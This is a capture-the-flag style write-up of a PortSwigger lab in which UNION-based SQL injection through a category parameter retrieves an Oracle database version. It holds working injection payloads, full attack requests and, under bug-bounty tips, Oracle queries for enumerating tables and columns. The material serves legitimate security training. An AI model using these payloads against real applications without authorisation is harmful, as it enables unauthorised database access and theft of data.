## Lab Goal

Identify the database type and retrieve the **Oracle database version** using a **UNION-based SQL Injection**.

---

# Vulnerability

The application filters products using the `category` parameter.

Example request:

```http
GET /filter?category=Corporate+gifts
```

The backend query is likely similar to:

```sql
SELECT name, description
FROM products
WHERE category='Corporate gifts';
```

User input is inserted directly into the SQL query, making the parameter vulnerable to SQL Injection.

---

# Discovery

Appending a single quote (`'`) to the category parameter caused:

```http
GET /filter?category=Corporate+gifts'
```

Response:

```
500 Internal Server Error
```

This confirms that the `category` parameter is injectable.

---

# Oracle Fingerprinting

The lab hints that the backend database is **Oracle**.

Unlike MySQL or PostgreSQL, Oracle requires every standalone `SELECT` statement to query from the special table:

```sql
dual
```

---

# Confirming UNION Injection

Test:

```sql
' UNION SELECT NULL,NULL FROM dual--
```

Request:

```http
GET /filter?category=Corporate+gifts' UNION SELECT NULL,NULL FROM dual--
```

Response:

```
200 OK
```

This confirms:

- UNION Injection works.
- The original query returns **2 columns**.
- Oracle syntax is valid.

---

# Testing Text Columns

To verify that both columns accept text values:

```sql
' UNION SELECT 'test','test' FROM dual--
```

Request:

```http
GET /filter?category=Corporate+gifts' UNION SELECT 'test','test' FROM dual--
```

Response:

```
200 OK
```

This confirms that both columns are compatible with text data.

---

# Retrieving the Oracle Version

Oracle stores version information in the dynamic performance view:

```sql
v$version
```

Specifically, the version string is stored in the:

```sql
banner
```

column.

Payload:

```sql
' UNION SELECT banner,NULL FROM v$version--
```

Request:

```http
GET /filter?category=Corporate+gifts' UNION SELECT banner,NULL FROM v$version--
```

The application displays the Oracle version string, solving the lab.

---

# Final SQL Query

Original query:

```sql
SELECT name, description
FROM products
WHERE category='Corporate gifts';
```

After injection:

```sql
SELECT name, description
FROM products
WHERE category='Corporate gifts'

UNION

SELECT banner, NULL
FROM v$version--
```

The UNION combines the original query with the injected query, allowing the database version to be displayed.

---

# Why It Works

Oracle exposes version information through the `v$version` view.

By injecting:

```sql
SELECT banner FROM v$version
```

the application displays the database version alongside the normal query results.

---

# Key Oracle Notes

Unlike other databases:

Standalone `SELECT` statements require:

```sql
FROM dual
```

Examples:

```sql
SELECT 'test'
FROM dual;
```

Oracle version information is stored in:

```sql
v$version
```

Useful column:

```sql
banner
```

---

# Key Learning Points

- Oracle requires `FROM dual` for standalone `SELECT` statements.
- `UNION SELECT NULL,NULL FROM dual` is a quick way to verify UNION injection.
- The `v$version` view contains Oracle version information.
- The `banner` column stores the readable version string.
- Database fingerprinting determines which SQL syntax and system tables to use.

---

# Bug Bounty Tips

When Oracle is identified:

Common targets include:

```
v$version

all_tables

all_tab_columns

dual
```

Useful Oracle queries:

Get version:

```sql
SELECT banner
FROM v$version;
```

List tables:

```sql
SELECT table_name
FROM all_tables;
```

List columns:

```sql
SELECT column_name
FROM all_tab_columns
WHERE table_name='USERS';
```

---

# Payloads Used

Detect SQL Injection:

```sql
'
```

Confirm UNION:

```sql
' UNION SELECT NULL,NULL FROM dual--
```

Test text columns:

```sql
' UNION SELECT 'test','test' FROM dual--
```

Retrieve Oracle version:

```sql
' UNION SELECT banner,NULL FROM v$version--
```

---

# PortSwigger Lab

**Topic:** Database Enumeration

**Technique:** UNION-Based SQL Injection

**Database:** Oracle

**Lab:** SQL injection attack, querying the database type and version on Oracle